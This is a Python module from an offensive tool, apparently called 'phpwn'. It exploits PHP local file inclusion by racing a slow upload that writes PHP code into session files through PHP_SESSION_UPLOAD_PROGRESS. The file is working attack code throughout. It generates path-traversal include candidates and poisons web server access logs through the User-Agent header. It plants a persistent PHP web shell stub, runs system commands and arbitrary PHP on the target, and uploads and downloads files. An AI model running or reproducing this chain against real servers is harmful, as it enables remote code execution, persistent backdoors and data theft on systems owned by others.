# -*- coding: utf-8 -*-
#
# phpwn — the race and what comes after it
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""The race and what comes after it.

:class:`Uploader` streams a slow multipart body whose
``PHP_SESSION_UPLOAD_PROGRESS`` field carries the PHP block, keeping the
poisoned session file on disk for the whole window; poller threads include
``sess_<sid>`` until the markers show up.  Once a window lands,
:meth:`Chain.plant_stub` writes a small two-hook PHP file next to the
sessions, so later commands (and file transfers, and reverse shells) are a
single request instead of a new race.
"""

from __future__ import annotations

import base64
import os
import re
import secrets
import threading
import time
import urllib.parse
from typing import Iterable, Optional

from . import discovery
from .http import open_socket
from .models import (LFI_PARAMS, PROG, SESSION_TEMPLATES,
                     WINDOWS_SESSION_TEMPLATES)
from . import payloads

MULTIPART_BOUNDARY = "----" + PROG + secrets.token_hex(8)


def session_templates(save_path: str, depth: int) -> list:
    path = save_path.rstrip("/")
    if depth > 0:
        levels = "".join("/{d%d}" % i for i in range(depth))
        return [f"{path}{levels}/sess_{{sid}}"]
    return [f"{path}/sess_{{sid}}"]


def expand_template(tmpl: str, sid: str) -> str:
    def depth_sub(match: "re.Match") -> str:
        index = int(match.group(1))
        return sid[2 * index:2 * index + 2] or "00"
    return re.sub(r"\{d(\d+)\}", depth_sub, tmpl).format(sid=sid)


def new_sid() -> str:
    return secrets.token_hex(16)


def extract_output(body: str, nonce: str) -> Optional[str]:
    if not body:
        return None
    start, end = f"{nonce}_S", f"{nonce}_E"
    first = body.find(start)
    if first < 0:
        return None
    last = body.find(end, first + len(start))
    if last < 0:
        return None
    return body[first + len(start):last]


# --------------------------------------------------------------------------- #
# poisoned upload
# --------------------------------------------------------------------------- #

def build_multipart(key: str, progress_name: str, file_bytes: int,
                    pads: int = 60) -> tuple:
    head = [
        f"--{MULTIPART_BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="{progress_name}"\r\n\r\n'
        f"{key}\r\n"
    ]
    for index in range(pads):
        head.append(
            f"--{MULTIPART_BOUNDARY}\r\n"
            f'Content-Disposition: form-data; name="pad{index}"\r\n\r\n'
            f"{'A' * 64}\r\n")
    head.append(
        f"--{MULTIPART_BOUNDARY}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="pwn.bin"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n")
    tail = f"\r\n--{MULTIPART_BOUNDARY}--\r\n"
    return "".join(head).encode(), tail.encode(), file_bytes


class Uploader(threading.Thread):
    def __init__(self, target, sid: str, key: str, opts, log):
        super().__init__(daemon=True, name="pwn-upload")
        self.target = target
        self.sid = sid
        self.key = key
        self.opts = opts
        self.log = log
        self.ready = threading.Event()
        self.done = threading.Event()
        self._stop = threading.Event()
        self.error = ""
        self.sent = 0
        self.total = 0

    def stop(self) -> None:
        self._stop.set()

    def window_bytes(self) -> int:
        per_second = self.opts.chunk_bytes / max(self.opts.chunk_delay, 0.0005)
        size = int(per_second * self.opts.window)
        return max(64 * 1024, min(size, self.opts.max_body))

    def run(self) -> None:
        sock = None
        try:
            sock = open_socket(self.target.host, self.target.port,
                               self.target.tls, self.opts.insecure,
                               self.opts.timeout, proxy=self.opts.proxy)
            head, tail, file_bytes = build_multipart(
                self.key, self.opts.progress_name, self.window_bytes())
            self.total = file_bytes
            request = (
                f"POST {self.target.path} HTTP/1.1\r\n"
                f"Host: {self.target.host_header}\r\n"
                f"User-Agent: {self.opts.user_agent}\r\n"
                f"Cookie: {self.opts.session_name}={self.sid}\r\n"
                f"Content-Type: multipart/form-data; boundary={MULTIPART_BOUNDARY}\r\n"
                f"Content-Length: {len(head) + file_bytes + len(tail)}\r\n"
                f"Connection: close\r\n\r\n").encode()
            sock.sendall(request)
            sock.sendall(head)
            self.ready.set()
            chunk = b"P" * self.opts.chunk_bytes
            sent = 0
            while sent < file_bytes and not self._stop.is_set():
                size = min(len(chunk), file_bytes - sent)
                sock.sendall(chunk[:size])
                sent += size
                self.sent = sent
                time.sleep(self.opts.chunk_delay)
            if sent >= file_bytes and not self._stop.is_set():
                sock.sendall(tail)
                sock.settimeout(min(self.opts.timeout, 5))
                try:
                    while sock.recv(8192):
                        pass
                except Exception:  # noqa: BLE001
                    pass
        except Exception as exc:  # noqa: BLE001
            self.error = str(exc)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
            self.ready.set()
            self.done.set()


# --------------------------------------------------------------------------- #
# evidence
# --------------------------------------------------------------------------- #

class Evidence:
    def __init__(self, root: str, target, enabled: bool = True):
        self.enabled = enabled
        self.root = root
        self.target = target
        self.dir = ""
        self._lock = threading.Lock()

    def _ensure(self) -> str:
        if not self.dir:
            stamp = time.strftime("%Y%m%d-%H%M%S")
            name = (f"{self.target.host}_{self.target.port}_{stamp}_"
                    f"{secrets.token_hex(2)}")
            self.dir = os.path.join(self.root,
                                    re.sub(r"[^A-Za-z0-9_.\-]", "_", name))
            os.makedirs(self.dir, exist_ok=True)
        return self.dir

    def request(self, method: str, url: str, status: int, note: str = "") -> None:
        if not self.enabled:
            return
        with self._lock:
            with open(os.path.join(self._ensure(), "requests.log"), "a",
                      encoding="utf-8") as handle:
                handle.write(f"{time.strftime('%H:%M:%S')} {method} {url} -> "
                             f"{status}" + (f" {note}" if note else "") + "\n")

    def save(self, name: str, data) -> None:
        if not self.enabled:
            return
        import json
        with self._lock:
            with open(os.path.join(self._ensure(), name), "w",
                      encoding="utf-8") as handle:
                if isinstance(data, str):
                    handle.write(data)
                else:
                    json.dump(data, handle, indent=2, ensure_ascii=False)
                    handle.write("\n")


# --------------------------------------------------------------------------- #
# the chain
# --------------------------------------------------------------------------- #

class Chain:
    def __init__(self, client, target, opts, log, evidence: Evidence = None):
        self.client = client
        self.target = target
        self.opts = opts
        self.log = log
        self.ev = evidence or Evidence("", target, enabled=False)

        self.params: list = []
        self.paths: list = []
        self.os_hint: str = ""
        self.session_name = opts.session_name or "PHPSESSID"
        self.progress_name = opts.progress_name or "PHP_SESSION_UPLOAD_PROGRESS"

        self._lock = threading.Lock()
        self._cursor = 0
        self._round: list = []
        self._sid = ""
        self.win_param = ""
        self.win_template = ""
        self.win_path = ""

    # -- configuration ------------------------------------------------------
    def add_param(self, name: str) -> None:
        if name and name not in self.params:
            self.params.append(name)

    def add_path(self, template: str) -> None:
        if template and template not in self.paths:
            self.paths.append(template)

    def configure(self, params: Iterable[str], info: dict) -> None:
        for name in list(params) + LFI_PARAMS:
            self.add_param(name)
        self.os_hint = info.get("os", "") or ""
        save_path = info.get("save_path") or self.opts.save_path
        depth = int(info.get("depth") or 0) or self.opts.save_depth
        templates = session_templates(save_path, depth) if save_path else []
        for template in templates:
            self.add_path(template)
        known = ([*WINDOWS_SESSION_TEMPLATES, *SESSION_TEMPLATES]
                 if self.os_hint == "windows" else SESSION_TEMPLATES)
        fallbacks = known if (self.opts.all_paths or not templates) else known[:6]
        for template in fallbacks:
            self.add_path(template)

    # -- session ------------------------------------------------------------
    def session_id(self) -> str:
        if self._sid:
            return self._sid
        sid = ""
        response = self.client.get(self.target.url)
        if response.status:
            sid = response.cookie(self.session_name)
            if not sid:
                for name, value in response.headers.items():
                    if name.lower() != "set-cookie":
                        continue
                    m = re.search(r"(?:^|[;,\s])([A-Za-z0-9_]+)=([a-f0-9]{26,64})",
                                  str(value))
                    if m:
                        self.session_name, sid = m.group(1), m.group(2)
                        break
        self._sid = sid or new_sid()
        self.log.debug(f"session {self.session_name}={self._sid}")
        return self._sid

    # -- candidates ---------------------------------------------------------
    def _build_candidates(self, sid: str) -> list:
        params = self.params[:10]
        paths = [expand_template(template, sid) for template in self.paths]
        candidates, seen = [], set()

        def push(param: str, path: str) -> None:
            if (param, path) not in seen:
                seen.add((param, path))
                candidates.append((param, path))

        if self.win_param and self.win_template:
            push(self.win_param, expand_template(self.win_template, sid))
        for param in params:
            for path in paths:
                push(param, path)
        if self.opts.traversal:
            for param in params[:4]:
                for path in paths[:4]:
                    if path.startswith("/"):
                        push(param, "../../../../../../" + path.lstrip("/"))
        return candidates[:self.opts.max_candidates]

    def _next_candidate(self) -> Optional[tuple]:
        with self._lock:
            if not self._round:
                return None
            if self._cursor >= len(self._round):
                self._cursor = 0
            item = self._round[self._cursor]
            self._cursor += 1
            return item

    # -- requests -----------------------------------------------------------
    def include(self, param: str, file_path: str,
                extra: dict = None):
        query = {param: file_path}
        if extra:
            query.update(extra)
        cookie = f"{self.session_name}={new_sid()}"
        verb = "GET"
        if self.opts.where == "post":
            verb = "POST"
            url = self.target.url
            response = self.client.post_form(url, query, headers={"Cookie": cookie})
        elif self.opts.where == "cookie":
            verb = "COOKIE"
            url = self.target.url
            cookie += "".join(f"; {k}={v}" for k, v in query.items())
            response = self.client.get(url, headers={"Cookie": cookie},
                                       timeout=min(self.opts.timeout, 6))
        else:
            if self.opts.inject:
                url = discovery.template_url(self.target, self.opts,
                                             param, file_path)
                for key, value in (extra or {}).items():
                    url += "&" + urllib.parse.urlencode({key: value})
            else:
                url = self.target.merge(query)
            response = self.client.get(url, headers={"Cookie": cookie},
                                       timeout=min(self.opts.timeout, 6))
        self.ev.request(verb, url, response.status,
                        f"[{len(response.body)}B]"
                        if response.status else response.error)
        return response

    # -- one poison window --------------------------------------------------
    def _remember(self, sid: str, param: str, path: str) -> None:
        with self._lock:
            self.win_param, self.win_path = param, path
            self.win_template = next(
                (t for t in self.paths if expand_template(t, sid) == path), "")

    def _poll(self, sid: str, nonce: str, deadline: float,
              found: threading.Event, sink: list) -> None:
        while not found.is_set() and time.time() < deadline:
            candidate = self._next_candidate()
            if candidate is None:
                time.sleep(0.05)
                continue
            param, path = candidate
            response = self.include(param, path)
            output = extract_output(response.body, nonce)
            if output is not None:
                self._remember(sid, param, path)
                sink.append(output)
                found.set()

    def _race(self, sid: str, stop: threading.Event) -> None:
        while not stop.is_set():
            try:
                self.client.get(self.target.url, headers={
                    "Cookie": f"{self.session_name}={sid}"}, timeout=3)
            except Exception:  # noqa: BLE001
                return

    def _progress(self, uploader: Uploader, deadline: float,
                  stop: threading.Event, found: threading.Event,
                  label: str) -> None:
        """Live progress line for the window: upload %, then polling time."""
        started = time.time()
        while not stop.is_set() and not found.is_set():
            elapsed = time.time() - started
            if uploader.total and uploader.sent < uploader.total:
                note = "uploading"
                pct = min(99, uploader.sent * 100 // uploader.total)
            else:
                note = "polling"
                pct = min(99, int(elapsed * 100 / max(1.0, self.opts.window)))
            width = 12
            fill = min(width, pct * width // 100)
            bar = "=" * fill + ">" + " " * (width - fill - 1) if fill < width \
                else "=" * width
            self.log.progress(
                f"{self.log.stamp()} "
                f"[{bar}] {pct:3d}% {label} · {note} · {elapsed:.1f}s")
            time.sleep(0.1)

    def _window(self, php_block: str, nonce: str, label: str) -> Optional[str]:
        sid = self.session_id()
        uploader = Uploader(self.target, sid, "x<?php " + php_block + "?>",
                            self.opts, self.log)
        uploader.start()
        if not uploader.ready.wait(6):
            uploader.stop()
            self.log.warn("upload never reached the wire")
            return None
        self._round = self._build_candidates(sid)
        self._cursor = 0
        self.log.debug(f"{len(self._round)} candidates · sid {sid[:10]}… "
                       f"· {uploader.total // 1024} KiB body")
        deadline = time.time() + self.opts.window
        found = threading.Event()
        sink: list = []

        racestop = threading.Event()
        if self.opts.race in ("destroy", "gc"):
            threading.Thread(target=self._race, args=(sid, racestop),
                             daemon=True, name="pwn-race").start()
        progress_stop = threading.Event()
        threading.Thread(target=self._progress,
                         args=(uploader, deadline, progress_stop, found, label),
                         daemon=True, name="pwn-progress").start()
        pollers = [threading.Thread(target=self._poll,
                                    args=(sid, nonce, deadline, found, sink),
                                    daemon=True, name=f"pwn-poll{i}")
                   for i in range(max(1, self.opts.poll_workers))]
        for thread in pollers:
            thread.start()
        for thread in pollers:
            thread.join(timeout=max(1.0, self.opts.window + 3))
        racestop.set()
        progress_stop.set()
        self.log.clear_progress()
        uploader.stop()
        uploader.join(timeout=6)
        if uploader.error:
            self.log.debug(f"upload: {uploader.error}")

        if sink:
            return sink[0]

        # Late sweep: with session.upload_progress.cleanup=Off the entry stays
        # in the session file after the upload ends, so a plain include still
        # executes it.  Try the head of the candidate list once more.
        for param, path in self._round[:6]:
            response = self.include(param, path)
            output = extract_output(response.body, nonce)
            if output is not None:
                self._remember(sid, param, path)
                return output
        return None

    # -- public -------------------------------------------------------------
    def run(self, command: str, rounds: int = None) -> Optional[str]:
        """Execute a system command through the race (base64, markers)."""
        return self._loop(payloads.command_block, command, rounds)

    def run_php(self, code: str, rounds: int = None) -> Optional[str]:
        """Eval PHP through the race; works with disable_functions hardening."""
        return self._loop(payloads.eval_block, code, rounds)

    def _loop(self, builder, payload_text: str,
              rounds: Optional[int]) -> Optional[str]:
        rounds = self.opts.rounds if rounds is None else rounds
        for attempt in range(1, max(1, rounds) + 1):
            nonce = "pwn" + secrets.token_hex(6)
            label = f"window {attempt}/{rounds}"
            started = time.time()
            output = self._window(builder(payload_text, nonce), nonce, label)
            if output is not None:
                self.log.debug(f"hit in {time.time() - started:.2f}s via "
                               f"{self.win_param}={self.win_path}")
                return output
            self.log.warn(f"window {attempt}/{rounds} missed")
        return None

    # -- persistent stub ----------------------------------------------------
    def plant_stub(self) -> Optional[str]:
        if not self.opts.stub or not self.win_path:
            return None
        directory = os.path.dirname(self.win_path) or "/tmp"
        if self.os_hint == "windows" and not re.match(r"^[A-Za-z]:", directory):
            directory = "C:/Windows/Temp"
        stub = f"{directory}/{PROG}_{secrets.token_hex(4)}.php"
        code = payloads.stub_code()
        command = f"printf %s '{payloads.b64(code)}' | base64 -d > '{stub}'"
        if self.os_hint == "windows":
            php = (f"file_put_contents('{stub}',"
                   f"base64_decode('{payloads.b64(code)}'));")
            planted = self.run_php(php, rounds=max(1, min(2, self.opts.rounds)))
        else:
            planted = self.run(command, rounds=max(1, min(2, self.opts.rounds)))
        if planted is None:
            return None
        if self.exec_stub_php(payloads.stub_probe_code(), stub) is None:
            self.log.debug(f"stub {stub} written but not executable")
            return None
        self.log.ok(f"persistent stub planted: {stub}")
        return stub

    def exec_stub(self, command: str, stub: str) -> Optional[str]:
        """One system command through the stub (the ``c`` hook)."""
        nonce = "pwn" + secrets.token_hex(6)
        response = self.include(self.win_param, stub,
                                extra={"m": nonce, "c": payloads.b64(command)})
        if response.status == 0:
            return None
        return extract_output(response.body, nonce)

    def exec_stub_php(self, code: str, stub: str) -> Optional[str]:
        """Eval PHP through the stub (the ``p`` hook; no system() needed)."""
        nonce = "pwn" + secrets.token_hex(6)
        response = self.include(self.win_param, stub,
                                extra={"m": nonce, "p": payloads.b64(code)})
        if response.status == 0:
            return None
        return extract_output(response.body, nonce)

    def remove_stub(self, stub: str) -> None:
        if self.exec_stub(f"rm -f '{stub}'", stub) is None:
            self.exec_stub_php(f"@unlink('{stub}');echo 'gone';", stub)

    # -- file transfer ------------------------------------------------------
    def upload_file(self, local_path: str, remote_path: str,
                    stub: str = "") -> bool:
        """Write a local file on the target, base64 chunks through eval."""
        with open(local_path, "rb") as handle:
            blob = base64.b64encode(handle.read()).decode()
        size = 1200
        chunks = [blob[i:i + size] for i in range(0, len(blob), size)] or [""]
        for index, chunk in enumerate(chunks):
            code = payloads.upload_code(remote_path, chunk, append=index > 0)
            output = (self.exec_stub_php(code, stub) if stub
                      else self.run_php(code))
            if output is None:
                return False
        return True

    def download_file(self, remote_path: str, stub: str = "") -> Optional[bytes]:
        """Read a file from the target; returns its bytes or None."""
        code = payloads.download_code(remote_path)
        output = (self.exec_stub_php(code, stub) if stub
                  else self.run_php(code))
        if output is None or output == "":
            return None
        try:
            return base64.b64decode(output.strip())
        except Exception:  # noqa: BLE001
            return None

    # -- fallback -----------------------------------------------------------
    def log_poison(self, command: str = "", php: str = "") -> Optional[str]:
        if not self.win_param:
            return None
        nonce = "pwn" + secrets.token_hex(6)
        block = (payloads.eval_block(php, nonce) if php
                 else payloads.command_block(command, nonce))
        user_agent = f"{self.opts.user_agent} <?php {block} ?>"
        self.client.get(self.target.url, headers={"User-Agent": user_agent})
        logs = [
            "/var/log/apache2/access.log",
            "/var/log/apache2/other_vhosts_access.log",
            "/var/log/httpd/access_log",
            "/var/log/nginx/access.log",
            "/var/log/apache/access.log",
            "/usr/local/apache/logs/access_log",
            "/usr/local/nginx/logs/access.log",
        ]
        for name in logs:
            response = self.include(self.win_param, name)
            output = extract_output(response.body, nonce)
            if output is not None:
                self.log.ok(f"log poisoning via {name}")
                return output
        return None
